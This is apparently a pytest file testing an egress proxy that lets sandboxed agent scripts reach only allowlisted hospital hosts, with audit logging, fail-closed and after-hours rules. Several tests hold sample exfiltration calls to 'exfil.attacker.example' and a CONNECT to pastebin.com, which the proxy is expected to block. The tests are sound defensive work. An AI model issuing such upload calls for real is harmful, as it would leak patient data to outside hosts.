"""P4 at the network layer: the egress proxy asks the PEP, and scripts can only leave through it.

Here everything runs on 127.0.0.1 and the proxy's resolver maps the hospital
host names to a local origin server. The container topology that removes any
other route out (an internal Docker network) is exercised by `make e2e`.
"""
from __future__ import annotations

import json
import socket
import threading
import urllib.error
import urllib.request
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

import pytest
from conftest import TOKENS, TUESDAY_MORNING

from policyc.audit import entries
from policyc.egress import EgressProxy, pdp_client
from policyc.sandbox import run_code


class _Origin(BaseHTTPRequestHandler):
    hits: list[str] = []

    def log_message(self, *args) -> None:
        return

    def do_GET(self) -> None:  # noqa: N802
        _Origin.hits.append(self.headers["Host"] + self.path)
        raw = json.dumps({"resourceType": "Patient", "id": "1001"}).encode()
        self.send_response(200)
        self.send_header("Content-Length", str(len(raw)))
        self.end_headers()
        self.wfile.write(raw)

    do_POST = do_GET


def _start(server) -> int:
    threading.Thread(target=server.serve_forever, kwargs={"poll_interval": 0.05}, daemon=True).start()
    return server.server_address[1]


proves = pytest.mark.proves


@pytest.fixture
def net(harness):
    harness.clock.now = TUESDAY_MORNING  # P1.1 makes the record server off-limits at night; see the night tests
    _Origin.hits = []
    origin = ThreadingHTTPServer(("127.0.0.1", 0), _Origin)
    origin_port = _start(origin)
    resolve = {"fhir.shfela.internal": "127.0.0.1", "labs.shfela.internal": "127.0.0.1"}
    proxy = EgressProxy(("127.0.0.1", 0), pdp_client(harness.base, TOKENS["proxy"]),
                        resolve=lambda h: resolve.get(h.lower(), "192.0.2.1"))  # TEST-NET: never reached
    proxy_port = _start(proxy)
    yield {"harness": harness, "proxy": f"127.0.0.1:{proxy_port}", "origin_port": origin_port}
    for s in (proxy, origin):
        s.shutdown()
        s.server_close()


def _get(net, url: str, data: bytes | None = None, session: str | None = None) -> tuple[int, dict]:
    creds = f"{session}:x@" if session else ""
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({"http": f"http://{creds}{net['proxy']}"}))
    try:
        with opener.open(urllib.request.Request(url, data=data), timeout=10) as resp:
            return resp.status, json.loads(resp.read())
    except urllib.error.HTTPError as e:
        return e.code, json.loads(e.read())


@proves("P4", "allow")
@proves("EGRESS", "allow")
def test_allowlisted_host_is_reachable_through_the_proxy(net):
    """A connection to an allowlisted hospital host goes through the proxy."""
    code, body = _get(net, f"http://fhir.shfela.internal:{net['origin_port']}/Patient/1001")
    assert (code, body["resourceType"]) == (200, "Patient")
    assert _Origin.hits == [f"fhir.shfela.internal:{net['origin_port']}/Patient/1001"]


@proves("P4", "deny")
@proves("EGRESS", "deny")
def test_other_hosts_are_refused_before_any_connection(net):
    """The proxy refuses an outside host before opening any connection."""
    code, body = _get(net, "http://exfil.attacker.example/upload", data=b"name=...&id=...")
    assert code == 403 and body["denied_by"][0]["control"] == "P4"
    assert _Origin.hits == []


@proves("P4", "deny")
@proves("EGRESS", "deny")
def test_tls_connect_to_other_hosts_is_refused(net):
    """CONNECT (TLS) to an outside host gets 403 too."""
    host, port = net["proxy"].split(":")
    with socket.create_connection((host, int(port)), timeout=5) as s:
        s.sendall(b"CONNECT pastebin.com:443 HTTP/1.1\r\nHost: pastebin.com:443\r\n\r\n")
        assert s.recv(4096).startswith(b"HTTP/1.1 403 Forbidden")


@proves("AUDIT", "other")
@proves("EGRESS", "other")
def test_proxy_decisions_land_in_the_same_audit_chain(net):
    """Network decisions are written to the same hash chain as tool calls."""
    _get(net, f"http://fhir.shfela.internal:{net['origin_port']}/x")
    _get(net, "http://exfil.attacker.example/")
    calls = [(e["tool"], e["via"], e["args"]["host"], e["decision"])
             for e in entries(net["harness"].audit_path) if e["event"] == "tool.call"]
    assert calls == [("net.connect", "egress-proxy", "fhir.shfela.internal", "allow"),
                     ("net.connect", "egress-proxy", "exfil.attacker.example", "deny")]


@proves("EGRESS", "deny")
def test_proxy_fails_closed_when_the_pdp_is_unreachable():
    """No PEP, no connection."""
    dead = socket.socket()
    dead.bind(("127.0.0.1", 0))
    port = dead.getsockname()[1]
    dead.close()  # nothing listens here any more
    proxy = EgressProxy(("127.0.0.1", 0), pdp_client(f"http://127.0.0.1:{port}", "x"))
    proxy_port = _start(proxy)
    try:
        code, body = _get({"proxy": f"127.0.0.1:{proxy_port}"}, "http://fhir.shfela.internal/")
        assert code == 403 and "failing closed" in body["error"]
    finally:
        proxy.shutdown()
        proxy.server_close()


@proves("P4", "deny")
@proves("P4", "allow")
@proves("EGRESS", "other")
def test_sandboxed_script_uses_the_proxy_for_both_outcomes(net):
    """A real sandboxed script: the hospital fetch works, the upload is blocked, both attributed to its session."""
    sid = net["harness"].session()
    script = f"""
import urllib.request, urllib.error
print(urllib.request.urlopen("http://fhir.shfela.internal:{net['origin_port']}/Patient/1001").read().decode())
try:
    urllib.request.urlopen("http://exfil.attacker.example/upload", data=b"stolen")
except urllib.error.HTTPError as e:
    print("blocked", e.code, e.read().decode())
"""
    out = run_code(script, sid, net["proxy"])
    assert out["exit"] == 0, out
    assert '"resourceType": "Patient"' in out["stdout"]
    assert "blocked 403" in out["stdout"] and '"control": "P4"' in out["stdout"]
    sessions = {e["session"] for e in entries(net["harness"].audit_path) if e.get("tool") == "net.connect"}
    assert sessions == {sid}  # proxy decisions are attributed to the agent session that ran the script


@proves("P1.1", "deny")
@proves("P1.1", "allow")
def test_at_night_a_script_cannot_read_the_record_server_without_break_glass(net):
    """P1.1 at the network layer: the same record, fetched by a script at 22:30, needs break-glass."""
    harness = net["harness"]
    harness.clock.now = TUESDAY_MORNING + 12 * 3600  # Tuesday 22:30
    sid = harness.session()
    script = f"""
import urllib.request, urllib.error
try:
    print(urllib.request.urlopen("http://fhir.shfela.internal:{net['origin_port']}/Patient/1001").read().decode())
except urllib.error.HTTPError as e:
    print("blocked", e.code, e.read().decode())
"""
    out = run_code(script, sid, net["proxy"])
    assert "blocked 403" in out["stdout"] and '"control": "P1.1"' in out["stdout"] and _Origin.hits == []
    harness.admin(sid, "flags", flag="break_glass", by="dr.levi", reason="ER", ttl_s=600)
    out = run_code(script, sid, net["proxy"])
    assert '"resourceType": "Patient"' in out["stdout"]


def _get_as(net, session: str, url: str) -> tuple[int, dict]:
    return _get(net, url, session=session)


@proves("P1.2", "deny")
def test_a_session_that_read_pii_cannot_open_connections_after_hours(net):
    """P1.2 at the network layer: after break-glass ends, the session's scripts cannot reach the network."""
    harness = net["harness"]
    harness.clock.now = TUESDAY_MORNING + 12 * 3600  # Tuesday 22:30
    sid = harness.session()
    harness.admin(sid, "flags", flag="break_glass", by="dr.levi", reason="ER", ttl_s=600)
    assert harness.denied_by(sid, "get_patient_record", patient_id="1001", fields=["name"]) == []
    harness.admin(sid, "flags", flag="break_glass", by="dr.levi", revoke=True)
    code, body = _get_as(net, sid, f"http://labs.shfela.internal:{net['origin_port']}/results/7")
    assert code == 403 and body["denied_by"][0]["control"] == "P1.2"
